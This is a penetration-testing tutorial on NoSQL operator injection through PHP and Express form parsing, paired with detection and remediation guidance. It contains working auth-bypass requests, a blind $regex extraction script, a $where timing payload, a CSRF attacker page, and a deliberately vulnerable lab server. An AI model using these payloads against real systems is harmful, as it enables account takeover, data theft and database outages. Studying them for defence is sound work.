# NoSQL Injection in Web Applications

NoSQL injection in a browser-facing application is almost never a flaw in the database — it is a flaw in the **parameter parser** between an HTML form and the query document, which quietly promotes a string the developer expected into an operator object the query engine obeys.

> [!warning] Authorized testing only
> Every technique below alters the meaning of a live database query. Operator injection into a login form logs you in as a real user; `$regex` extraction reads other people's data one character at a time; `$where` runs JavaScript inside the database process and can trivially stall it. Use these only against systems you own or hold explicit written authorisation to test, and prefer the disposable lab application built later in this note.

---

## Overview

`CWE-943: Improper Neutralization of Special Elements in Data Query Logic` is the generic weakness, and MongoDB is where it surfaces most, because MongoDB's query language *is* a document. There is no string to break out of, no quote to close, no comment marker to swallow the rest of a statement. There is a JSON-shaped object whose **keys** carry meaning: `{ username: "alice" }` is an equality test; `{ username: { $ne: null } }` is a different query the driver serialises just as happily.

That reframes the class. SQL injection asks *"can I inject syntax into a string?"*. NoSQL injection asks *"can I make the application build a nested object where it intended a scalar?"* — and in web applications the answer is decided before the query is written, by the code that turned the HTTP request into variables. PHP's `parse_str()` and Node's `qs` library both read square brackets in a parameter *name* as a nesting instruction, so an HTML form field named `username[$ne]` arrives in the handler as an object with a `$ne` key. No JavaScript, no JSON, no custom client — a `<form>` and a browser suffice.

Two families need different tests:

- **Operator injection** — structural. `$ne`, `$gt`, `$regex`, `$in`, `$exists` change what the query *matches*. The common case; no code execution involved.
- **Server-side JavaScript injection** — `$where`, and `$function` / `$accumulator` in aggregation. A JavaScript expression evaluated per document. Rarer, noisier, far more dangerous.

> [!note] Course boundary
> This note owns the **browser-delivered path**: HTML forms, query strings, and the PHP/Node parameter-parsing quirks that make them exploitable. NoSQL Injection in the API Security course covers the same weakness reached through a JSON API body and a bearer token. Read both; neither repeats the other.

---

## How It Works

### The query is a document, not a string

A vulnerable Express login concatenates nothing:

```javascript
// VULNERABLE — no string building anywhere, and that is the point
app.post('/login', async (req, res) => {
  const user = await db.collection('users').findOne({
    username: req.body.username,
    password: req.body.password
  });
  if (user) { req.session.uid = user._id; return res.redirect('/account'); }
  res.status(401).render('login', { error: 'Invalid credentials' });
});
```

The developer's model is *these are strings*. The driver's model is *whatever object you handed me*. If `req.body.password` is `{ "$ne": null }` the query becomes `{ username: "admin", password: { $ne: null } }` — *"the user named admin, whose password is not null"* — true for every account that has a password.

### Where the string becomes an object

This is the part that decides whether a web form is exploitable at all, and the part the API-side treatment never needs.

**PHP.** `parse_str()` — and therefore `$_GET`, `$_POST`, `$_REQUEST` — reads `[` and `]` in a parameter name as array syntax. Verified locally on PHP 8.4.22:

```php
<?php
parse_str('username[$ne]=x&password[$ne]=y&q[$regex]=^adm', $out);
echo json_encode($out), "\n";
// {"username":{"$ne":"x"},"password":{"$ne":"y"},"q":{"$regex":"^adm"}}
```

The PHP MongoDB driver serialises that associative array straight into a BSON document. Nothing else is required.

**Node / Express.** `express.urlencoded({ extended: true })` parses with [`qs`](https://github.com/ljharb/qs), which implements the same nesting. Verified against `qs` 6.15.3:

```javascript
const qs = require('qs');
console.log(JSON.stringify(qs.parse('username[$ne]=x&password[$ne]=y')));
// {"username":{"$ne":"x"},"password":{"$ne":"y"}}
console.log(JSON.stringify(qs.parse('q[$regex]=^adm&q[$options]=i')));
// {"q":{"$regex":"^adm","$options":"i"}}
```

The defaults matter and they changed. `body-parser`'s README says the `extended` syntax *"allows for rich objects and arrays to be encoded into the URL-encoded format… Defaults to `false`"*, and the [Express 5 migration guide](https://expressjs.com/en/guide/migrating-5.html) records two relevant breaks: *"The `express.urlencoded` method makes the `extended` option `false` by default"* and *"The default query parser has been changed from 'extended' to 'simple'."* An Express 4 application using the historic `extended: true` is a candidate on both body and query string; a stock Express 5 application is not, unless the developer opted back in.

**JSON bodies.** Trivially typed — send `{"password":{"$ne":null}}`. Reachable by same-origin `fetch()`, but *not* by a cross-origin attacker page, because `application/json` triggers a CORS preflight. That path is the API course's ground.

| Request | PHP `$_POST` | Express 4 `extended:true` | Express 5 default |
| --- | --- | --- | --- |
| `username=admin` | `"admin"` | `"admin"` | `"admin"` |
| `username[$ne]=x` | `["$ne" => "x"]` | `{$ne:"x"}` | literal key `username[$ne]` |
| `username[]=a&username[]=b` | `["a","b"]` | `["a","b"]` | literal key `username[]` |

The middle row is the whole vulnerability.

### The operators worth carrying

| Operator | Meaning | Testing use |
| --- | --- | --- |
| `$ne` | not equal | The canonical bypass: `{$ne:null}` matches everything with a value. |
| `$gt` / `$gte` | greater than | `{$gt:""}` matches any non-empty string; a fallback when `$ne` is filtered. |
| `$in` / `$nin` | set membership | `{$in:["admin","root"]}` targets a shortlist; `$nin` inverts a deny-list. |
| `$regex` | pattern match | The blind-extraction primitive. Pairs with `$options:"i"`. |
| `$exists` | field presence | Schema discovery without reading a value. |
| `$or` / `$nor` | boolean | Rebuild the predicate when a field name is attacker-controlled. |
| `$expr` | aggregation expression in a query | Compare two fields of the same document. |
| `$where` | server-side JavaScript | Per-document code evaluation; timing oracle and DoS. |

### `$where` and server-side JavaScript

`$where` accepts *"either a string containing a JavaScript expression or a full JavaScript function"*, running it per document with the document exposed as `this`. It needs server-side JavaScript, which is **on by default** and disabled with `security.javascriptEnabled: false` or `--noscripting`. Two version facts to pin down before reporting:

- Since **MongoDB 4.2.1**, `$where` no longer supports the deprecated BSON type *JavaScript code with scope* (BSON type 15).
- Starting in **MongoDB 8.0**, the manual states *"server-side JavaScript functions (`$accumulator`, `$function`, `$where`) are deprecated"*, and the server logs a warning when they run.

The sandbox is not Node: no `require`, no `child_process`, no `db` handle. `$where` is a **data-extraction and denial-of-service** primitive, not a remote-shell primitive. Treat claims otherwise with suspicion.

---

## Finding It

### Step 1 — Fingerprint before you fuzz

```bash
curl -sI https://target.example/login | grep -iE 'x-powered-by|server|set-cookie'
# X-Powered-By: Express        -> Node
# Set-Cookie: connect.sid=...  -> express-session
# Set-Cookie: PHPSESSID=...    -> PHP; parse_str nesting is always on

# 24-character lowercase hex where an integer ID belongs = ObjectId = MongoDB
curl -s https://target.example/products | grep -oE '\b[0-9a-f]{24}\b' | head
```

An `ObjectId` in a URL is the single most reliable MongoDB indicator. Record it alongside the rest of [[Identify-Application-Entry-Points]].

### Step 2 — Type confusion against a real login form

Baseline first, form-encoded exactly as a browser sends it:

```http
POST /login HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 31
Origin: https://target.example
Cookie: connect.sid=s%3AbaSeLine.xxxxx

username=admin&password=wrongpw
```

```http
HTTP/1.1 401 Unauthorized
Content-Type: text/html; charset=utf-8
Content-Length: 1842

<!doctype html><html><body><p class="error">Invalid credentials</p></body></html>
```

Now the probe. Only the parameter **names** change; the values are irrelevant:

```http
POST /login HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 31
Origin: https://target.example
Cookie: connect.sid=s%3AbaSeLine.xxxxx

username[$ne]=x&password[$ne]=x
```

```http
HTTP/1.1 302 Found
Location: /account
Set-Cookie: connect.sid=s%3AnEwSess.yyyyy; Path=/; HttpOnly; SameSite=Lax
Content-Length: 0
```

A 302 with a fresh session cookie is a confirmed authentication bypass. You are the **first user in natural collection order** — usually the earliest-created account, frequently the administrator.

### Step 3 — The query-string variant

The same parser handles `req.query`, and search or listing endpoints return data rather than a boolean:

```http
GET /search?q%5B%24regex%5D=.*&limit=100 HTTP/1.1
Host: target.example
Cookie: connect.sid=s%3AbaSeLine.xxxxx
```

Compare the row count against `?q=` (empty) and `?q=zzzzzz` (no matches). Encode the container characters, not the `$`:

```text
q[$regex]=^adm    ->  q%5B%24regex%5D=%5Eadm
q[$options]=i     ->  q%5B%24options%5D=i
```

### Step 4 — Read the errors

```text
MongoServerError                    driver error surfaced to the user
CastError: Cast to string failed    Mongoose schema casting rejected your object
unknown operator: $foo              your object DID reach the query engine
$regex has to be a string           injected $regex with the wrong type
Can't canonicalize query            malformed operator combination reached the server
```

`unknown operator:` is the best result short of a bypass — it proves the object survived every layer and was parsed as a query operator.

### Step 5 — Detecting `$where`

Only where a stall is acceptable, and with a bounded busy-wait:

```http
POST /login HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 78

username[$where]=var s=Date.now();while(Date.now()-s<3000){};return true&password=x
```

A response roughly three seconds late, which returns promptly when `3000` becomes `0`, confirms server-side JavaScript. Repeat once to rule out network noise, then stop.

### Step 6 — "Parser refused" is not "application is safe"

If the response echoes `username[$ne]` verbatim, you are likely against Express 5 with `extended: false`, where the bracketed text is a literal key. That is a configuration mitigation, not a fixed sink. Retest the JSON path:

```http
POST /api/login HTTP/1.1
Host: target.example
Content-Type: application/json
Content-Length: 44

{"username":"admin","password":{"$ne":null}}
```

### Step 7 — Widen the parameter surface

```bash
ffuf -w params.txt:PARAM -X POST \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     -d 'PARAM[$ne]=x' -u https://target.example/login -fc 401 -mc all

cat urls.txt | qsreplace '[$ne]=x' | httpx -silent -status-code
```

Corpus tooling is covered in Recon-Tools and [[Get-all-urls]]; the Burp equivalent is a cluster-bomb attack from [[Intruder]].

---

## Exploitation

### Authentication bypass, targeted

Landing on "some user" is a proof of concept; landing on a *named* user is the finding. Pin the username, inject into the password only:

```http
POST /login HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 30
Origin: https://target.example

username=admin&password[$ne]=x
```

```http
HTTP/1.1 302 Found
Location: /account
Set-Cookie: connect.sid=s%3AaDm1nSess.zzzzz; Path=/; HttpOnly; SameSite=Lax
```

**This only works if the password comparison happens inside the query.** If the application fetches the document by username and then calls `bcrypt.compare()` in application code, the injected `$ne` still matches but the compare fails and you get a 401. That is not a dead end: it is a **username enumeration** oracle, because `username[$ne]=x&password=x` now behaves differently for existing and non-existent accounts. Fold it into [[Username-User-Email-Enumeration]] rather than discarding it.

Alternatives when `$ne` is filtered:

```text
username=admin&password[$gt]=
username=admin&password[$regex]=.*
username[$in][]=admin&username[$in][]=administrator&password[$ne]=x
```

### Blind extraction with anchored `$regex`

`$regex` turns a boolean response into a character oracle. The trick is **anchoring**: `^A` is true only if the value starts with `A`, so you walk the string one position at a time.

Length first, so you know when to stop — `^.{60}$` is true only for a value of exactly 60 characters, which is a bcrypt hash:

```http
POST /login HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 39

username=admin&password[$regex]=^.{60}$
```

Then the characters. A complete driver over the **form-encoded** endpoint:

```python
#!/usr/bin/env python3
"""Blind NoSQL extraction through an HTML login form. Authorised testing only."""
import re, string, requests

BASE, TARGET_USER, FIELD, SUCCESS = "http://127.0.0.1:3000/login", "admin", "password", 302
CHARSET = string.ascii_letters + string.digits + "./$"          # bcrypt alphabet

def oracle(pattern: str) -> bool:
    r = requests.post(BASE,
                      data={"username": TARGET_USER, f"{FIELD}[$regex]": pattern},
                      allow_redirects=False, timeout=10)
    return r.status_code == SUCCESS

def find_length(max_len: int = 128) -> int:
    for n in range(1, max_len + 1):
        if oracle(f"^.{{{n}}}$"):
            return n
    raise RuntimeError("length not found within bound")

def extract(length: int) -> str:
    found = ""
    for _ in range(length):
        for c in CHARSET:
            # escape metacharacters in the known prefix AND the candidate
            if oracle("^" + re.escape(found + c)):
                found += c
                print(f"[+] {found}", flush=True)
                break
        else:
            raise RuntimeError(f"no candidate matched after {found!r}")
    return found

if __name__ == "__main__":
    n = find_length()
    print(f"[*] {FIELD} length = {n}")
    print(f"[*] {FIELD} = {extract(n)}")
```

Two details separate a working script from a hanging one. **Escape the prefix** — once you recover a `.` or a `$`, an unescaped prefix silently changes the pattern and every later probe fails. **Anchor at the start only** while walking; `^…$` belongs to the length probe alone, because an unanchored pattern matches anywhere and confirms characters in the wrong order.

The valuable targets are rarely passwords. Password-reset tokens, TOTP seeds, API keys and session identifiers stored on the user document are one request per character away and, unlike a bcrypt hash, immediately usable.

### Fields the application never intended you to query

```text
# Price filter -> free items, or every item
GET /shop?maxPrice[$gt]=0
GET /shop?category[$ne]=nonexistent

# Ownership check reduced to "any document"
GET /invoice?id=507f1f77bcf86cd799439011&ownerId[$ne]=someone

# Field discovery without reading a value
GET /search?resetToken[$exists]=true
GET /search?isAdmin[$exists]=true

# Negation to invert a deny-list
GET /users?role[$nin][]=guest
```

`$exists` enumerates the document schema without disclosing data, which often justifies severity even where extraction is blocked. The `ownerId` case is an access-control failure wearing injection clothing — cross-reference [[Insecure-Direct-Object-References(IDOR)]].

### `$where` as an extraction and DoS primitive

```text
# Boolean oracle without $regex (useful when $regex is filtered)
username[$where]=this.username=='admin' && this.password[0]=='$'

# Field enumeration
username[$where]=Object.keys(this).indexOf('resetToken') > -1
```

> [!caution] `$where` is a reliable denial of service
> The expression is evaluated **once per scanned document**, single-threaded, with no index assistance. A 2-second busy-wait against a 50,000-document collection is not a 2-second delay — it is a database outage. Never fire an unbounded loop, and get explicit sign-off before any timing payload touches a system with real users.

### Cross-origin delivery — why this belongs in the web course

A form-encoded injection endpoint is reachable **cross-origin from an attacker's page**: `application/x-www-form-urlencoded` is a CORS-safelisted content type and a form submission triggers no preflight. Where the vulnerable action is state-changing and CSRF protection is weak, operator injection and CSRF compose. Complete attacker page:

```html
<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Loading your rewards…</title>
</head>
<body>
  <p>One moment, redirecting…</p>

  <!-- No preflight: safelisted content type, and the payload rides in the
       field NAMES, so nothing here needs script beyond the auto-submit. -->
  <form id="x" method="POST"
        action="https://target.example/account/transfer"
        enctype="application/x-www-form-urlencoded">
    <input type="hidden" name="recipient"        value="attacker">
    <input type="hidden" name="amount"           value="1">
    <!-- turn the server-side ownership check into "any account" -->
    <input type="hidden" name="sourceOwner[$ne]" value="nobody">
  </form>

  <script>document.getElementById('x').submit();</script>
</body>
</html>
```

The request is issued by the victim's browser with their ambient session cookie. If the endpoint rejects it, note *why*: a missing `SameSite=Strict`, an absent CSRF token, or an unenforced `Origin` check is each a separate finding. See [[Cross-site-Request-Forgery-(CSRF-XSRF)]] and [[SameSite-Cookie-Bypass]].

### Building the lab

A minimal, deliberately vulnerable Express target. Run it on loopback only.

```javascript
// nosqli-lab.js — node nosqli-lab.js   (npm i express express-session mongodb)
const express = require('express'), session = require('express-session');
const { MongoClient } = require('mongodb');
const app = express();

// The vulnerability is configured here, not in the route:
app.use(express.urlencoded({ extended: true }));   // qs parser -> nested objects
app.set('query parser', 'extended');               // same for req.query
app.use(session({ secret: 'lab', resave: false, saveUninitialized: false }));

let users;
app.post('/login', async (req, res) => {
  const user = await users.findOne({                 // VULNERABLE: no type check
    username: req.body.username,
    password: req.body.password
  });
  if (!user) return res.status(401).send('<p class="error">Invalid credentials</p>');
  req.session.uid = String(user._id);
  res.redirect(302, '/account');
});
app.get('/account', (req, res) =>
  res.send(req.session.uid ? `<h1>Welcome, uid ${req.session.uid}</h1>` : 'Log in first'));

(async () => {
  const cli = await MongoClient.connect('mongodb://127.0.0.1:27017');
  users = cli.db('nosqli_lab').collection('users');
  await users.deleteMany({});
  await users.insertMany([
    { username: 'admin', password: 'S3cr3t-Adm1n!', role: 'admin', resetToken: 'rst_9f2c41ab' },
    { username: 'alice', password: 'hunter2', role: 'user' }
  ]);
  app.listen(3000, '127.0.0.1', () => console.log('lab on http://127.0.0.1:3000'));
})();
```

Send `username[$ne]=x&password[$ne]=x`, then recover `resetToken` with the extraction script above. The PHP variant needs no separate lab — `findOne(['username' => $_POST['username'], 'password' => $_POST['password']])` is the whole sink, because `parse_str` does the rest. Owasp-Juice-Shop ships MongoDB-backed challenges if you would rather attack something you did not write.

---

## Impact

| Outcome | Mechanism | Typical severity |
| --- | --- | --- |
| Authentication bypass as an arbitrary user | `{$ne:null}` where the password is compared inside the query | Critical |
| Authentication bypass as a *chosen* user (admin) | Username pinned, operator injected into the password only | Critical |
| Username / account enumeration | Differential response when the compare happens in app code | Medium |
| Extraction of secrets from user documents | Anchored `$regex` oracle over reset tokens, API keys, TOTP seeds | High to Critical |
| Full collection disclosure | `$regex: ".*"` or `$ne` on a listing or search filter | High |
| Schema disclosure | `$exists` probing for undocumented fields | Low to Medium |
| Authorisation bypass / IDOR | Operator injected into an ownership or tenancy filter | High |
| Business-logic abuse | `$gt` / `$lt` on price, quota, expiry or discount filters | Medium to High |
| Denial of service | `$where` busy-wait, or catastrophic-backtracking `$regex` | High |
| Cross-origin exploitation of any of the above | Form-encoded endpoint reachable from an attacker page, no preflight | Raises severity |

Impact is capped by *where the comparison happens*, so say so explicitly: *"the password is compared inside the query document, so operator injection is a complete authentication bypass"* is a different finding from *"the password is verified with bcrypt in application code, so the injection yields enumeration and search-filter abuse only."*

---

## Detection

**In the application.** The high-signal detection is a type assertion, not a pattern match. Keys beginning with `$` and keys containing `.` are the two shapes that carry meaning to MongoDB, and neither appears in legitimate form input:

```javascript
function flagNonScalar(req, res, next) {
  const bad = [];
  const walk = (obj, path = '') => {
    for (const [k, v] of Object.entries(obj || {})) {
      if (k.startsWith('$') || k.includes('.')) bad.push(path + k);
      if (v && typeof v === 'object') walk(v, path + k + '.');
    }
  };
  walk(req.body); walk(req.query);
  if (bad.length) req.log.warn({ event: 'nosql_operator_in_input', keys: bad, ip: req.ip });
  next();
}
```

**In the database.** The profiler records the query shape, which is exactly what changes under attack:

```javascript
db.setProfilingLevel(1, { slowms: 100 });
db.system.profile.find({ "command.filter": { $exists: true } }).sort({ ts: -1 }).limit(20);
```

Alert on a filter containing `$ne`, `$regex`, `$gt` or `$where` on a collection whose known query shapes are equality-only; on a run of near-identical `$regex` queries against one document, which is the signature of character-by-character extraction; on a `COLLSCAN` where an index normally serves; and on any `$where` at all — from MongoDB 8.0 the server logs a deprecation warning you can key on.

**At the edge.** Rate limiting is genuinely effective, because blind extraction needs hundreds to thousands of requests against one account — see [[Rate-limiting]]. Alert on repeated authentication attempts for a single username that end in *success*.

**In logs already collected.** Request bodies are usually not logged, so grep historic access logs for the query-string form: `%5B%24` (URL-encoded `[$`), and the literal `[$ne]`, `[$gt]`, `[$regex]`, `[$where]`.

---

## Remediation

**1. Cast at the trust boundary.** `String({$ne:null})` yields `"[object Object]"`, which matches nothing:

```javascript
const username = String(req.body.username ?? '');
const password = String(req.body.password ?? '');
```

```php
$username = (string)($_POST['username'] ?? '');
$password = (string)($_POST['password'] ?? '');
```

One line, and it closes operator injection outright — but it must reach *every* value, which is why schema validation is the maintainable version.

**2. Validate against a schema at the edge.** Reject rather than coerce, so the attempt stays visible:

```javascript
const { z } = require('zod');
const LoginSchema = z.object({
  username: z.string().min(1).max(64).regex(/^[A-Za-z0-9._-]+$/),
  password: z.string().min(1).max(256)
}).strict();

app.post('/login', (req, res, next) => {
  const parsed = LoginSchema.safeParse(req.body);
  if (!parsed.success) return res.status(400).json({ error: 'invalid input' });
  req.validated = parsed.data;          // guaranteed strings from here on
  next();
});
```

`.strict()` matters: it rejects unknown keys, stopping an attacker smuggling an extra field into the query alongside valid ones.

**3. Use the ODM's own guard.** Mongoose ships `sanitizeFilter`, which wraps *"any nested objects that have a property whose name starts with `$` in a `$eq`"*:

```javascript
mongoose.set('sanitizeFilter', true);
// { username: 'val', pwd: { $ne: null } }  ->  { username: 'val', pwd: { $eq: { $ne: null } } }

// legitimate operator use is opted back in explicitly:
const filter = { username: 'val', createdAt: mongoose.trusted({ $gte: cutoff }) };
```

It defaults to `false` and must be turned on deliberately.

> [!warning] Do not reach for `express-mongo-sanitize` on Express 5
> That middleware mutates `req.query` in place. Express 5 made `req.query` a getter — *"The `req.query` property is no longer a writable property and is instead a getter"* — so the assignment either throws `TypeError: Cannot set property query of #<IncomingMessage> which has only a getter` or, in wrapped variants, silently sanitises nothing. A control that fails open is worse than none. Validate and cast instead, or sanitise into a new property such as `req.sanitizedQuery` and read only from that.

**4. Keep the restrictive parser defaults.** Express 5's `extended: false` body parser and `simple` query parser remove bracket nesting entirely, and most Express 4 applications never needed nested form data:

```javascript
app.use(express.urlencoded({ extended: false }));
app.set('query parser', 'simple');
```

Defence in depth, not the fix — the JSON body path is untouched by it.

**5. Never compare a password inside the query.** Fetch by username, then verify in application code. This alone downgrades a complete authentication bypass to an enumeration issue:

```javascript
const user = await users.findOne({ username: String(req.body.username ?? '') });
const ok = user && await bcrypt.compare(String(req.body.password ?? ''), user.passwordHash);
```

**6. Disable server-side JavaScript.** Unless the application genuinely uses `$where`, `$function` or `$accumulator` — almost none do — set `security.javascriptEnabled: false` in `mongod.conf`, or start with `--noscripting`. Where a computed comparison really is needed the manual recommends `$expr`, which executes no JavaScript; `$function` is preferred over `$where` if custom code is unavoidable.

**7. Cap the blast radius, and review the sink.** Bound `$regex`-fed inputs by length, apply MongoDB JSON-schema validation to the collection, and give the application's database user only the roles it needs — none of these prevent injection, but all limit what a missed instance is worth. In source review — see [[Source-Code-Review-Methodology]] — grep for `findOne(`, `find(`, `updateOne(` and `deleteMany(`, then check whether any argument traces to `req.body`, `req.query`, `req.params`, `$_GET`, `$_POST` or `$_REQUEST` without an intervening cast or schema parse. That finds more instances in an afternoon than fuzzing finds in a week.

---

## References

- [MongoDB Manual — `$where`](https://www.mongodb.com/docs/manual/reference/operator/query/where/) — MongoDB 8.0 deprecation, BSON-type-15 removal in 4.2.1, `security.javascriptEnabled` / `--noscripting`, and the `$expr` / `$function` recommendation.
- [MongoDB Manual — Database Profiler](https://www.mongodb.com/docs/manual/tutorial/manage-the-database-profiler/)
- [Express — Migrating to Express 5](https://expressjs.com/en/guide/migrating-5.html) — `extended` default, query-parser default, `req.query` as a getter.
- [`body-parser` README](https://github.com/expressjs/body-parser) — the `extended` option and the `qs` library.
- [Mongoose — `sanitizeFilter` and `trusted()`](https://mongoosejs.com/docs/api/mongoose.html)
- [PHP Manual — `parse_str`](https://www.php.net/manual/en/function.parse-str.php)
- [OWASP Web Security Testing Guide — Testing for NoSQL Injection (WSTG-INPV-05)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.6-Testing_for_NoSQL_Injection)
- [PortSwigger Web Security Academy — NoSQL injection](https://portswigger.net/web-security/nosql-injection)
- [CWE-943: Improper Neutralization of Special Elements in Data Query Logic](https://cwe.mitre.org/data/definitions/943.html)
- [PayloadsAllTheThings — NoSQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/NoSQL%20Injection)

---

## Related

- NoSQL Injection in APIs — the same weakness reached through a JSON API body and bearer token.
- [[LDAP-Injection-in-Web-Applications]] — the other non-SQL query language reachable from a web form, and the closest structural cousin.
- [[SQL-Injection(SQLi)]] — the relational original; contrast "break out of a string" with "promote a string to an object".
- [[Blind-SQL-Injection]] — the boolean-oracle discipline that drives anchored `$regex` extraction.
- [[XPath-Injection]] — the XML analogue, useful for seeing the pattern outside SQL and MongoDB.
- [[Server-Side-Prototype-Pollution]] — the other Node class that turns bracket-nested parameter names into unexpected objects.
- [[Methods-of-Giving-Input-in-Web-Applications]] — where form-encoded, query-string and JSON inputs differ, which decides which path is exploitable.
- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — how a form-encoded injection endpoint becomes remotely triggerable from an attacker page.
- [[Insecure-Direct-Object-References(IDOR)]] — operator injection into an ownership filter is an access-control failure in injection clothing.
- [[Username-User-Email-Enumeration]] — the fallback finding when the password is verified in application code.
- [[Rate-limiting]] — the control that makes blind character-by-character extraction impractical.
- [[Injection/Readme|Injection Attacks]] — module hub.
